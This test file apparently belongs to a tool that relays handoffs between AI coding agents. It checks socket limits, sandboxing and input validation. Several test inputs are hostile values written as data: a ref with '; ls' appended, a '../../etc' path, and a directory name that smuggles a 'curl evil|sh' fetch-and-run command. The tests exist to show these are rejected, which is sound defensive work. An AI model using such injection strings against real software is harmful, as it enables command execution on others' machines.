import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawn, spawnSync } from 'node:child_process';
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync, existsSync, realpathSync } from 'node:fs';
import { createConnection, type Server } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import type { paneForAccount } from '../dist/agents.js';
import type { HandoffOptions, Origin } from '../dist/handoff.js';
import type { Answer } from '../dist/relay-socket.js';

const root = realpathSync(mkdtempSync(join(tmpdir(), 'kronik-socket-')));
process.on('exit', () => rmSync(root, { recursive: true, force: true }));
process.env.KRONIK_STATE_DIR = join(root, 'state');
process.env.KRONIK_CONFIG_DIR = join(root, 'config');
process.env.KRONIK_RUNTIME_DIR = join(root, 'run');
// Never run: with it, a handoff to the sandbox gets past the check for Linux.
process.env.KRONIK_SANDBOX_SCRIPT = '/nonexistent';

const { parseRequest, listen, unlisten, request, socketAccounts, MAX_LINE, MAX_CONNECTIONS, MAX_OPEN, LINE_TIMEOUT_MS, LINGER_MS } =
    await import('../dist/relay-socket.js');
const { answerRequest, answerTabRequest, syncSockets } = await import('../dist/relay.js');
const { handoff, agentStarted, fromAgent, UsageError } = await import('../dist/handoff.js');
const { socketPath, writeState, recordFile, readRecords } = await import('../dist/config.js');
const { NoAccountError } = await import('../dist/accounts.js');

const kronik = fileURLToPath(new URL('../bin/kronik.js', import.meta.url));

test('requests are checked: method, params and their types', () => {
    assert.deepEqual(parseRequest('{"method":"handoff","params":{"ref":"PR 2","model":"opus","split":"right","dryRun":true}}'), {
        method: 'handoff',
        params: { ref: 'PR 2', model: 'opus', split: 'right', dryRun: true },
    });
    assert.deepEqual(parseRequest('{"method":"presence","params":{"show":"chat","text":""}}').params, { show: 'chat', text: '' });
    for (const bad of [
        'not json',
        '[]',
        '{"method":"run","params":{}}',
        '{"method":["presence"],"params":{"show":"chat"}}',
        '{"method":"handoff","params":{"cwd":"/etc"}}',
        '{"method":"handoff","params":{"launcher":"/bin/sh"}}',
        '{"method":"handoff","params":{"auto":"yes"}}',
        '{"method":"handoff","params":{},"from":"tab-9"}',
        '{"method":"presence","params":{"show":"online"}}',
        '{"method":"presence","params":{"show":"chat","account":"x-tab-2"}}',
    ]) {
        assert.throws(() => parseRequest(bad), { name: 'Error' }, bad);
    }
});

/** A bare answer, without the result that the relay's own have. */
const OK = { ok: true } as Answer;
const resultOf = (a: Answer): any => (assert.ok(a.ok), a.result);
const errorOf = (a: Answer) => (assert.ok(!a.ok), a.error);

/** A converse account, as `converse accounts` lists it, that is an agent's in a room unless `cfg` says otherwise. */
const account = (name: string, room: string, cfg = {}) => {
    const config = join(root, `${name}.json`);
    writeFileSync(config, JSON.stringify({ mode: 'bot', nick: 'yoda', policy: { rooms: [room] }, ...cfg }));
    return { name, config };
};

test('the sockets are for every agent account of each configured workspace', () => {
    const config = { workspaces: { Kronik: { room: 'k@c.org' }, Webshop: { room: 's@c.org' } } };
    const accounts = [
        account('one', 'k@c.org'),
        account('two', 'K@c.org'),
        account('three', 's@c.org'),
        account('four', 'other@c.org'),
        account('jc', 'k@c.org', { mode: 'as_user' }),
    ];
    assert.deepEqual(socketAccounts(config, accounts), ['one', 'two', 'three']);
});

test('a client that sends no line is dropped, and a socket takes few connections', async () => {
    const path = join(root, 'slow', 'sock');
    let release = () => {};
    const held = new Promise<void>((r) => (release = r));
    const server = await listen(path, () => held.then(() => OK));
    try {
        // Fill the socket with waiting requests: the next one gets a refusal.
        const waiting = Array.from({ length: MAX_CONNECTIONS }, () => request(path, 'presence', { show: 'dnd' }));
        await new Promise((r) => setTimeout(r, 100));
        const refused = await request(path, 'presence', { show: 'dnd' });
        assert.equal(refused.ok, false);
        assert.match(errorOf(refused).message, /busy/);
        release();
        for (const w of await Promise.all(waiting)) assert.equal(w.ok, true);
        const started = Date.now();
        await new Promise<void>((resolve) => {
            const conn = createConnection(path);
            conn.on('error', () => {});
            // One that keeps sending doesn't put it off.
            const trickle = setInterval(() => {
                if (Date.now() - started < LINE_TIMEOUT_MS + 5000) conn.write(' ');
                else conn.destroy(); // The relay should have closed it by now.
            }, 1000);
            conn.on('close', () => {
                clearInterval(trickle);
                resolve();
            });
            conn.write('{"method":');
        });
        const took = Date.now() - started;
        assert.ok(took >= LINE_TIMEOUT_MS - 500 && took < LINE_TIMEOUT_MS + 5000, `closed after ${took}ms`);
    } finally {
        unlisten(server, path);
    }
});

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
const LINE = '{"method":"presence","params":{"show":"dnd"}}\n';

/** How many connections the server has open, each a descriptor of the relay's. */
const openAt = (server: Server) => new Promise<number>((resolve, reject) => server.getConnections((e, n) => (e ? reject(e) : resolve(n))));

/**
 * A client that never closes its side, not even when the relay does. `text`
 * is what it has read, and `closed` resolves once the relay has gone.
 */
const holdOn = (path: string, send = '') => {
    const conn = createConnection({ path, allowHalfOpen: true });
    const client = { conn, text: '', closed: new Promise((r) => conn.on('end', r)) };
    conn.setEncoding('utf8');
    conn.on('error', () => {});
    conn.on('data', (chunk) => (client.text += chunk));
    if (send) conn.write(send);
    return client;
};

test('an answered client that holds on is dropped, and the limit starts at the answer', async () => {
    const path = join(root, 'answered', 'sock');
    const slow = LINGER_MS + 500;
    const server = await listen(path, () => sleep(slow).then(() => OK));
    const clients = Array.from({ length: MAX_CONNECTIONS }, () => holdOn(path, LINE));
    try {
        await sleep(slow - 200);
        assert.equal(await openAt(server), MAX_CONNECTIONS, 'they wait for a slow answer');
        await Promise.all(clients.map((c) => c.closed));
        for (const c of clients) assert.deepEqual(JSON.parse(c.text), { ok: true });
        // One that keeps sending doesn't put it off.
        const chatter = setInterval(() => clients[0].conn.write('x'), 100);
        await sleep(LINGER_MS + 500);
        clearInterval(chatter);
        assert.equal(await openAt(server), 0);
    } finally {
        for (const c of clients) c.conn.destroy();
        unlisten(server, path);
    }
});

for (const [name, send] of [
    ['that sent nothing', ''],
    ['that sent its request', LINE],
]) {
    test(`a refused client ${name} reads why, and is dropped when it holds on or dies`, async () => {
        const path = join(root, `refused-${send.length}`, 'sock');
        const server = await listen(path, () => new Promise(() => {}));
        const busy = Array.from({ length: MAX_CONNECTIONS }, () => holdOn(path, LINE));
        const refused: ReturnType<typeof holdOn>[] = [];
        try {
            await sleep(100);
            for (let i = 0; i < 4; i++) refused.push(holdOn(path, send));
            await Promise.all(refused.map((c) => c.closed));
            for (const c of refused) assert.match(JSON.parse(c.text).error.message, /busy/);
            assert.equal(await openAt(server), MAX_CONNECTIONS + refused.length);
            refused[0].conn.destroy();
            await sleep(100);
            assert.equal(await openAt(server), MAX_CONNECTIONS + refused.length - 1, 'one that dies goes at once');
            await sleep(LINGER_MS + 500);
            assert.equal(await openAt(server), MAX_CONNECTIONS, 'only the waiting requests are left');
        } finally {
            for (const c of [...busy, ...refused]) c.conn.destroy();
            unlisten(server, path);
        }
    });
}

test('a client that connects as fast as it can stays within a fixed number of connections', async () => {
    const path = join(root, 'flood', 'sock');
    const server = await listen(path, () => OK);
    const clients: ReturnType<typeof holdOn>[] = [];
    let most = 0;
    try {
        for (let round = 0; round < 20; round++) {
            for (let i = 0; i < 20; i++) clients.push(holdOn(path, i % 2 ? LINE : ''));
            await sleep(10);
            most = Math.max(most, await openAt(server));
        }
        assert.equal(most, MAX_OPEN);
        for (const c of clients) c.conn.destroy();
        await sleep(200);
        assert.equal(await openAt(server), 0);
        assert.equal((await request(path, 'presence', { show: 'dnd' })).ok, true, 'it serves again');
    } finally {
        for (const c of clients) c.conn.destroy();
        unlisten(server, path);
    }
});

test('a client that goes while its request waits aborts it', async () => {
    const path = join(root, 'gone', 'sock');
    let aborted: (yes: boolean) => void = () => {};
    const seen = new Promise<boolean>((r) => (aborted = r));
    const server = await listen(path, (line, signal) => {
        signal.addEventListener('abort', () => aborted(true));
        return new Promise(() => {});
    });
    try {
        const conn = createConnection(path);
        conn.on('error', () => {});
        conn.write('{"method":"handoff","params":{"ref":"PR 2"}}\n');
        await new Promise((r) => setTimeout(r, 100));
        conn.destroy();
        assert.equal(await Promise.race([seen, new Promise((r) => setTimeout(() => r(false), 2000))]), true);
    } finally {
        unlisten(server, path);
    }
});

test('a socket is in a 0700 directory, answers one line, and drops an endless one', async () => {
    const path = join(root, 'sockets', 'a-tab-1', 'sock');
    mkdirSync(join(root, 'sockets', 'a-tab-1'), { recursive: true, mode: 0o755 }); // A launcher made it.
    const server = await listen(path, async (line) => ({ ok: true, result: { got: JSON.parse(line) } }));
    try {
        assert.equal(statSync(join(root, 'sockets', 'a-tab-1')).mode & 0o777, 0o700);
        const answer = await request(path, 'presence', { show: 'dnd', text: 'hi' });
        assert.deepEqual(resultOf(answer).got, { method: 'presence', params: { show: 'dnd', text: 'hi' } });

        const closed = await new Promise<boolean>((resolve) => {
            const conn = createConnection(path);
            conn.on('error', () => {});
            conn.on('close', () => resolve(true));
            conn.write('x'.repeat(MAX_LINE + 10));
        });
        assert.ok(closed);
    } finally {
        unlisten(server, path);
    }
    assert.ok(!existsSync(path));
    assert.ok(existsSync(join(root, 'sockets', 'a-tab-1')), 'the directory stays, for a sandbox that has it mounted');
});

test('the relay keeps a socket per configured account, and removes those of accounts gone', async () => {
    const run = process.env.KRONIK_RUNTIME_DIR!;
    mkdirSync(join(run, 'old-tab-1'), { recursive: true });
    mkdirSync(join(run, 'old-kitt'), { recursive: true });
    writeFileSync(join(run, 'old-kitt', 'sock'), '');
    writeFileSync(join(run, 'old-tab-1', 'sock'), ''); // Left by a relay that died.
    const sockets = new Map();
    const config = { workspaces: { Sync: { room: 'sync@c.org' } } };
    const onRequest = async (account: string): Promise<Answer> => ({ ok: true, result: { account } });
    await syncSockets(
        sockets,
        ['sync-tab-1', 'sync-tab-2'].map((name) => account(name, 'sync@c.org')),
        onRequest,
        { config },
    );
    try {
        assert.deepEqual([...sockets.keys()].sort(), ['sync-tab-1', 'sync-tab-2']);
        for (const old of ['old-tab-1', 'old-kitt']) assert.ok(!existsSync(join(run, old, 'sock')), old);
        assert.ok(existsSync(join(run, 'old-tab-1')), 'directories stay, for sandboxes that have them mounted');
        assert.deepEqual(resultOf(await request(socketPath('sync-tab-2'), 'presence', { show: 'chat' })), { account: 'sync-tab-2' });

        rmSync(socketPath('sync-tab-1')); // Something cleaned the runtime dir.
        await syncSockets(sockets, [account('sync-tab-1', 'sync@c.org')], onRequest, { config });
        assert.ok(existsSync(socketPath('sync-tab-1')), 'a socket file that went is made again');
        assert.deepEqual([...sockets.keys()], ['sync-tab-1']);
        assert.ok(!existsSync(socketPath('sync-tab-2')));
        assert.ok(existsSync(join(run, 'sync-tab-2')));
    } finally {
        for (const [account, server] of sockets) unlisten(server, socketPath(account));
    }
});

test("an account named after its agent has a socket, also while its config can't be read; the user's own has none", async () => {
    const accounts = [account('sync-yoda', 'sync@c.org'), account('sync-admin', 'sync@c.org', { mode: 'as_user' })];
    const sockets = new Map();
    const sync = () => syncSockets(sockets, accounts, async () => OK, { config: { workspaces: { Sync: { room: 'sync@c.org' } } } });
    try {
        await sync();
        assert.deepEqual([...sockets.keys()], ['sync-yoda']);
        writeFileSync(accounts[0].config, '{');
        await sync();
        assert.ok(existsSync(socketPath('sync-yoda')));
        writeFileSync(accounts[0].config, JSON.stringify({ mode: 'as_user' }));
        await sync();
        assert.equal(existsSync(socketPath('sync-yoda')), false);
    } finally {
        for (const [name, server] of sockets) unlisten(server, socketPath(name));
    }
});

test('the asker is the socket, and errors keep their exit codes', async () => {
    const seen: unknown[][] = [];
    const record = (...args: unknown[]) => seen.push(args);
    assert.deepEqual(await answerRequest('k-tab-4', '{"method":"presence","params":{"show":"chat"}}', { record }), {
        ok: true,
        result: {},
    });
    assert.deepEqual(seen, [['k-tab-4', 'chat', '']]);

    const asked: string[] = [];
    const from = (account: string) => (asked.push(account), { cwd: `/of/${account}` } as Origin);
    const runHandoff = async (opts: HandoffOptions, where: () => Origin) => ({ output: `${opts.ref} from ${where().cwd}` });
    const ok = await answerRequest('k-tab-4', '{"method":"handoff","params":{"ref":"PR 2"}}', { runHandoff, from });
    assert.equal(resultOf(ok).output, 'PR 2 from /of/k-tab-4');

    const signal = AbortSignal.abort();
    const passed = await answerRequest('k', '{"method":"handoff","params":{"ref":"PR 2"}}', {
        runHandoff: async (opts, where, s) => ({ output: String(s === signal) }),
        signal,
    });
    assert.equal(resultOf(passed).output, 'true', 'the hang-up signal reaches the handoff');

    const broken = await answerRequest('k', '{"method":"presence","params":{"show":"dnd"}}', {
        record: () => {
            throw new Error('read-only');
        },
    });
    assert.deepEqual(errorOf(broken), { exit: 1, message: 'read-only' });

    const throwing = (e: Error) => async () => {
        throw e;
    };
    const line = '{"method":"handoff","params":{"ref":"PR 2"}}';
    assert.equal(errorOf(await answerRequest('k', line, { runHandoff: throwing(new UsageError('bad')) })).exit, 2);
    assert.equal(errorOf(await answerRequest('k', line, { runHandoff: throwing(new NoAccountError('full')) })).exit, 3);
    assert.equal(errorOf(await answerRequest('k', line, { runHandoff: throwing(new Error('boom')) })).exit, 1);
    assert.equal(errorOf(await answerRequest('k', '{"method":"nope"}')).exit, 2);
});

test('a handoff for a socket starts from the asker tab and its pane directory', async () => {
    // A repo for the asker's pane, fake herdr and converse, and a config.
    const repo = join(root, 'repo');
    mkdirSync(repo);
    execFileSync('git', ['-C', repo, 'init', '-q']);
    const bin = join(root, 'bin');
    mkdirSync(bin);
    mkdirSync(process.env.KRONIK_CONFIG_DIR!, { recursive: true });
    writeFileSync(
        join(process.env.KRONIK_CONFIG_DIR!, 'config.json'),
        JSON.stringify({ workspaces: { Test: { room: 'test@muc.example.org', launcher: '/bin/launch' } } }),
    );
    const accounts = ['test-tab-1', 'test-tab-2'].map((name) => {
        const config = join(root, `${name}.json`);
        const nick = name === 'test-tab-2' ? 'gizmo' : 'bender';
        writeFileSync(config, JSON.stringify({ nick, mode: 'bot', owner: 'me@example.org', policy: { rooms: ['test@muc.example.org'] } }));
        return { name, config, jid: `${name}@example.org` };
    });
    const herdr: Record<string, any> = {
        'workspace list': { workspaces: [{ workspace_id: 'w1', label: 'Test' }] },
        'workspace get': { workspace: { workspace_id: 'w1', label: 'Test' } },
        'tab get': { tab: { tab_id: 'w1:t1', workspace_id: 'w1', label: 'Something' } },
        'pane get': { pane: { pane_id: 'w1:p1', tab_id: 'w1:t1', workspace_id: 'w1', agent: 'claude', cwd: repo } },
        'tab list': { tabs: [{ tab_id: 'w1:t1', workspace_id: 'w1', label: 'Something' }] },
        'pane list': { panes: [{ pane_id: 'w1:p1', tab_id: 'w1:t1', workspace_id: 'w1', agent: 'claude', cwd: repo }] },
    };
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nconst r = ${JSON.stringify(herdr)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );
    writeFileSync(join(bin, 'converse'), `#!/usr/bin/env node\nfor (const a of ${JSON.stringify(accounts)}) console.log(JSON.stringify(a));\n`);
    chmodSync(join(bin, 'herdr'), 0o755);
    chmodSync(join(bin, 'converse'), 0o755);
    process.env.HERDR_BIN_PATH = join(bin, 'herdr');
    process.env.KRONIK_CONVERSE_BIN = join(bin, 'converse');
    // Nothing of the relay's own environment may steer it.
    process.env.HERDR_WORKSPACE_ID = 'elsewhere';
    process.env.HERDR_PANE_ID = 'elsewhere:p9';

    writeState(recordFile('agents', 'w1:p1'), { account: 'test-tab-1', at: 1 });
    const r = await handoff({ ref: 'PR 2', dryRun: true }, () => fromAgent('test-tab-1'));
    assert.equal(r.nick, 'gizmo');
    assert.deepEqual(
        readRecords('agents').map(([id]) => id),
        ['w1:p1'],
        'a dry run takes no account',
    );
    assert.match(r.output, new RegExp(`open tab "gizmo: PR 2" in ${repo} as test-tab-2`));
    assert.match(r.output, /started in this tab by bender,/);
    assert.match(r.output, /CONVERSE_ROOM=test@muc\.example\.org/);
    assert.match(r.output, new RegExp(`KRONIK_SOCKET=${socketPath('test-tab-2')}`));

    // Beside the asker, in the pane of the account that asks, not the relay's own.
    const split = await handoff({ ref: 'PR 2', split: 'right', dryRun: true }, () => fromAgent('test-tab-1'));
    assert.match(split.output, /^Would split pane w1:p1 \(right\) of tab "Something" \(w1:t1\) in /);
    assert.equal(split.tabId, 'w1:t1');

    // A GitHub issue, here and in another repo: the title has room for the number.
    for (const [ref, what] of [
        ['#17', 'GitHub issue #17'],
        ['some-owner/some-repo#17', 'GitHub issue #17 in some-owner/some-repo'],
    ]) {
        const issue = await handoff({ ref, dryRun: true }, () => fromAgent('test-tab-1'));
        assert.match(issue.output, new RegExp(`open tab "gizmo: #17" in ${repo} as test-tab-2`));
        assert.ok(issue.output.includes(`to take ${what}. Read it on GitHub`), issue.output);
    }
    await assert.rejects(
        handoff({ ref: '#17; ls', dryRun: true }, () => fromAgent('test-tab-1')),
        UsageError,
    );
    // The same without the relay, from the asker's own tab.
    const local = spawnSync(process.execPath, [kronik, 'handoff', '--dry-run', 'owner/repo#17'], {
        cwd: repo,
        encoding: 'utf8',
        env: { ...process.env, KRONIK_SOCKET: '', HERDR_ENV: '1', HERDR_WORKSPACE_ID: 'w1', HERDR_PANE_ID: 'w1:p1' },
    });
    assert.equal(local.status, 0, local.stderr);
    assert.match(local.stdout, /open tab "gizmo: #17"[^]*to take GitHub issue #17 in owner\/repo\./);

    assert.throws(() => fromAgent('test-tab-2'), /no agent is running as test-tab-2/);

    // A session to resume, where it ran, with no worktree: through the relay and without it.
    const resume = '0b1c2d3e-4f50-4617-8899-aabbccddeeff';
    const resumed = new RegExp(`open tab "gizmo" in ${repo} as test-tab-2[^]*/bin/launch claude -- --resume ${resume} -- '`);
    const again = await handoff({ resume, repo, dryRun: true, worktree: true }, () => fromAgent('test-tab-1'));
    assert.match(again.output, resumed);
    assert.match(again.output, /resumed in this tab by bender, .*Your name is now gizmo and your XMPP account test-tab-2/);
    const here = (...args: string[]) =>
        spawnSync(process.execPath, [kronik, 'handoff', ...args], {
            cwd: root,
            encoding: 'utf8',
            env: { ...process.env, KRONIK_SOCKET: '', HERDR_ENV: '1', HERDR_WORKSPACE_ID: 'w1', HERDR_PANE_ID: 'w1:p1' },
        });
    const direct = here('--dry-run', '--resume', resume, '--repo', repo);
    assert.equal(direct.status, 0, direct.stderr);
    assert.match(direct.stdout, resumed);
    // Kronik's own sandbox: the session must be in the state it gives Claude.
    const claudeState = join(root, 'claude-state');
    writeFileSync(
        join(process.env.KRONIK_CONFIG_DIR!, 'config.json'),
        JSON.stringify({ workspaces: { Test: { room: 'test@muc.example.org', sandbox: { env: { CLAUDE_SANDBOX_HOME: claudeState } } } } }),
    );
    const saved = { CLAUDE_SANDBOX_HOME: process.env.CLAUDE_SANDBOX_HOME, CLAUDE_CONFIG_DIR: process.env.CLAUDE_CONFIG_DIR };
    for (const name of Object.keys(saved)) delete process.env[name];
    const sandboxed = (dir = repo) => handoff({ resume, repo: dir, dryRun: true }, () => fromAgent('test-tab-1'));
    await assert.rejects(sandboxed(), (e) => e instanceof UsageError && e.message.includes(`no session ${resume} in ${claudeState}/projects`));
    const kept = join(claudeState, 'projects', repo.replace(/[^A-Za-z0-9]/g, '-'));
    mkdirSync(kept, { recursive: true });
    writeFileSync(join(kept, `${resume}.jsonl`), '');
    assert.match((await sandboxed()).output, new RegExp(`KRONIK_START_DIR=${repo} .*sandbox claude -- --resume ${resume} `));

    // In an agent's worktree, only that agent's account will do, and only while none runs on it.
    const as = ['-c', 'user.name=x', '-c', 'user.email=x@x', '-c', 'commit.gpgsign=false'];
    execFileSync('git', ['-C', repo, ...as, 'commit', '-q', '--allow-empty', '-m', 'x']);
    const [free, busy] = ['gizmo', 'bender'].map((name) => {
        const dir = join(repo, '.claude/worktrees', name);
        execFileSync('git', ['-C', repo, 'worktree', 'add', '-q', dir]);
        const at = join(claudeState, 'projects', dir.replace(/[^A-Za-z0-9]/g, '-'));
        mkdirSync(at);
        writeFileSync(join(at, `${resume}.jsonl`), '');
        return dir;
    });
    assert.match((await sandboxed(free)).output, new RegExp(`open tab "gizmo" in ${free} as test-tab-2`));
    await assert.rejects(sandboxed(busy), /test-tab-1, whose worktree that is, has an agent running/);
    // Nor further down in it, even in a repo of its own there.
    const below = join(busy, 'sub');
    execFileSync('git', ['init', '-q', below]);
    const belowState = join(claudeState, 'projects', below.replace(/[^A-Za-z0-9]/g, '-'));
    mkdirSync(belowState);
    writeFileSync(join(belowState, `${resume}.jsonl`), '');
    const from = (cwd: string) => handoff({ resume, dryRun: true }, () => ({ ...fromAgent('test-tab-1'), cwd }));
    await assert.rejects(from(below), /test-tab-1, whose worktree that is, has an agent running/);
    // An account whose config can't be read stops only what may be its own worktree.
    const byOne = fromAgent('test-tab-1');
    const good = readFileSync(accounts[0].config, 'utf8');
    writeFileSync(accounts[0].config, '{');
    const unread = (cwd: string) => handoff({ resume, dryRun: true }, { ...byOne, cwd });
    assert.match((await unread(free)).output, /as test-tab-2/);
    await assert.rejects(unread(busy));
    writeFileSync(accounts[0].config, good);
    // A launcher of the user's wouldn't notice a link put in its place.
    writeFileSync(
        join(process.env.KRONIK_CONFIG_DIR!, 'config.json'),
        JSON.stringify({ workspaces: { Test: { room: 'test@muc.example.org', launcher: '/bin/launch' } } }),
    );
    await assert.rejects(sandboxed(free), (e) => e instanceof UsageError && /only with Kronik's own sandbox/.test(e.message));
    await assert.rejects(from(free), (e) => e instanceof UsageError && /only with Kronik's own sandbox/.test(e.message), 'without --repo');
    for (const [name, value] of Object.entries(saved)) if (value !== undefined) process.env[name] = value;

    // Without a launcher, the new agent would run unsandboxed.
    writeFileSync(join(process.env.KRONIK_CONFIG_DIR!, 'config.json'), JSON.stringify({ workspaces: { Test: { room: 'test@muc.example.org' } } }));
    assert.throws(() => fromAgent('test-tab-1'), /no sandbox or launcher.*unsandboxed/);
    writeFileSync(
        join(process.env.KRONIK_CONFIG_DIR!, 'config.json'),
        JSON.stringify({ workspaces: { Test: { room: 'test@muc.example.org', launcher: '/bin/launch' } } }),
    );

    // The pane's directory as it is: no git runs there on the host.
    writeFileSync(join(repo, '.git', 'config'), '[core]\n\thooksPath = /nonexistent\n\tbare = maybe\n');
    const wt = await handoff({ ref: 'PR 2', dryRun: true }, () => fromAgent('test-tab-1'));
    assert.match(wt.output, new RegExp(`in ${repo} as`));
    await assert.rejects(
        handoff({ ref: 'PR 2', harness: 'codex', dryRun: true }, () => fromAgent('test-tab-1')),
        UsageError,
    );
    await assert.rejects(
        handoff({ ref: 'PR 2', run: '../../etc', dryRun: true }, () => fromAgent('test-tab-1')),
        UsageError,
    );

    // --repo: another repo that a pane in the workspace is in, and no other.
    const other = join(root, 'other');
    mkdirSync(other);
    execFileSync('git', ['-C', other, 'init', '-q']);
    herdr['pane list'].panes.push({ pane_id: 'w1:p9', tab_id: 'w1:t1', workspace_id: 'w1', cwd: other });
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nconst r = ${JSON.stringify(herdr)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );
    const there = await handoff({ ref: 'PR 2', repo: other, dryRun: true }, () => fromAgent('test-tab-1'));
    assert.match(there.output, new RegExp(`open tab "gizmo: PR 2" in ${other} as test-tab-2`));
    assert.match(there.output, /--worktree gizmo/);
    await assert.rejects(
        handoff({ ref: 'PR 2', repo: root, worktree: false, dryRun: true }, () => fromAgent('test-tab-1')),
        /is neither/,
    );
    await assert.rejects(
        handoff({ ref: 'PR 2', repo: 'other', dryRun: true }, () => fromAgent('test-tab-1')),
        /absolute path/,
    );
    herdr['pane list'].panes.pop();
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nconst r = ${JSON.stringify(herdr)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );

    // Or one that no pane is in, inside the sandbox's rw_dirs.
    const configured = (ws: object) =>
        writeFileSync(join(process.env.KRONIK_CONFIG_DIR!, 'config.json'), JSON.stringify({ workspaces: { Test: { room: 'test@muc.example.org', ...ws } } }));
    const toOther = () => handoff({ ref: 'PR 2', repo: other, dryRun: true }, () => fromAgent('test-tab-1'));
    configured({ sandbox: { rw_dirs: [root] } });
    const sibling = await toOther();
    assert.match(sibling.output, new RegExp(`open tab "gizmo: PR 2" in ${other} as test-tab-2`));
    assert.match(sibling.output, new RegExp(`KRONIK_START_DIR=${other} `));
    // Also where the agent starts in the pane's directory.
    const own = await handoff({ ref: 'PR 2', dryRun: true }, () => fromAgent('test-tab-1'));
    assert.match(own.output, new RegExp(`KRONIK_START_DIR=${repo} `));
    // Read-only there, by each setting that says so.
    for (const ro of [{ ref_dirs: [other] }, { project_root: other }, { env: { REF_DIRS: `/x ${other}` } }, { env: { RO_BINDS: `/x:${other}` } }]) {
        configured({ sandbox: { rw_dirs: [root], ...ro } });
        await assert.rejects(toOther(), /is neither/, JSON.stringify(ro));
    }
    configured({ sandbox: {} });
    await assert.rejects(toOther(), /is neither/);
    // The user's own launcher may not mount them.
    configured({ launcher: '/bin/launch', sandbox: { rw_dirs: [root] } });
    await assert.rejects(toOther(), /is neither/);
    configured({ launcher: '/bin/launch' });

    // A pane in a subdirectory or a worktree isn't a main checkout.
    mkdirSync(join(repo, 'sub'));
    herdr['pane list'].panes[0].cwd = join(repo, 'sub');
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nconst r = ${JSON.stringify(herdr)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );
    await assert.rejects(
        handoff({ ref: 'PR 2', dryRun: true }, () => fromAgent('test-tab-1')),
        /isn't a repo's main checkout/,
    );
    const flat = await handoff({ ref: 'PR 2', worktree: false, dryRun: true }, () => fromAgent('test-tab-1'));
    assert.match(flat.output, new RegExp(`in ${join(repo, 'sub')} as`));

    // Nor is a directory that has become a link to another.
    symlinkSync(other, join(root, 'pane-link'));
    herdr['pane list'].panes[0].cwd = join(root, 'pane-link');
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nconst r = ${JSON.stringify(herdr)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );
    assert.throws(() => fromAgent('test-tab-1'), /reached through a link/);

    // A directory name with a control character is never typed into a shell.
    herdr['pane list'].panes[0].cwd = `${repo}/x\x03curl evil|sh #`;
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nconst r = ${JSON.stringify(herdr)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );
    assert.throws(() => fromAgent('test-tab-1'), /control characters/);

    // A real handoff: the socket is on the agent's command line, not in the
    // new tab's environment, where the host shell would have it too.
    herdr['pane list'].panes[0].cwd = repo;
    herdr['tab create'] = {
        tab: { tab_id: 'w1:t2', workspace_id: 'w1', label: 'gizmo: PR 2' },
        root_pane: { pane_id: 'w1:p2', tab_id: 'w1:t2', workspace_id: 'w1' },
    };
    herdr['pane run'] = {};
    herdr['pane get'] = { pane: { pane_id: 'w1:p2', tab_id: 'w1:t2', workspace_id: 'w1', agent: 'claude' } };
    herdr['pane process-info'] = { process_info: { shell_pid: 1, foreground_processes: [{ pid: 1 }, { pid: 2 }] } };
    const calls = join(root, 'herdr-calls');
    writeFileSync(
        join(bin, 'herdr'),
        `#!/usr/bin/env node\nrequire('fs').appendFileSync(${JSON.stringify(calls)}, JSON.stringify(process.argv.slice(2)) + '\\n');\n` +
            `const r = ${JSON.stringify(herdr)}[process.argv.slice(2, 4).join(' ')];\n` +
            `if (!r) process.exit(1);\nconsole.log(JSON.stringify({ result: r }));\n`,
    );
    writeFileSync(
        join(process.env.KRONIK_CONFIG_DIR!, 'config.json'),
        JSON.stringify({ workspaces: { Test: { room: 'test@muc.example.org', launcher: '/bin/launch' } } }),
    );
    // What an earlier agent in tab 2 left: its delegates, and a post it never got.
    const { recordDelegate, delegatesOf, runSince } = await import('../dist/runs.js');
    const { enqueue, pending } = await import('../dist/queue.js');
    recordDelegate('test-tab-2', 'test-tab-9');
    enqueue('test-tab-2', 'old', 'old', { postedAt: '2026-12-14T00:00:00.000Z' });
    // With a breakout room.
    writeFileSync(
        join(bin, 'converse'),
        `#!/usr/bin/env node\nconst a = process.argv.slice(2).join(' ');\n` +
            // The first name is taken.
            `const taken = ${JSON.stringify(join(root, 'taken'))}, fs = require('fs');\n` +
            `if (a.startsWith('rooms create')) { console.log(JSON.stringify({ created: fs.existsSync(taken) })); fs.writeFileSync(taken, ''); }\n` +
            `else if (a.startsWith('accounts')) for (const x of ${JSON.stringify(accounts)}) console.log(JSON.stringify(x));\n`,
    );
    const asked = Date.now();
    const { output } = await handoff({ ref: 'PR 2', breakout: true }, () => fromAgent('test-tab-1'));
    const [, breakout] = output.match(/breakout room (test-bender-gizmo-[a-z]+-[a-z]+-[a-z]+@muc\.example\.org)$/)!;
    const since = runSince('test-tab-2')!;
    assert.ok(since >= asked && since < asked + 2000, 'its run starts with the handoff, not once it is up');
    assert.equal(delegatesOf('test-tab-2').size, 0);
    assert.deepEqual(pending('test-tab-2'), []);
    assert.deepEqual([...delegatesOf('test-tab-1')], ['test-tab-2']);
    const argvs = readFileSync(calls, 'utf8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l));
    const create = argvs.find((a) => a[0] === 'tab' && a[1] === 'create');
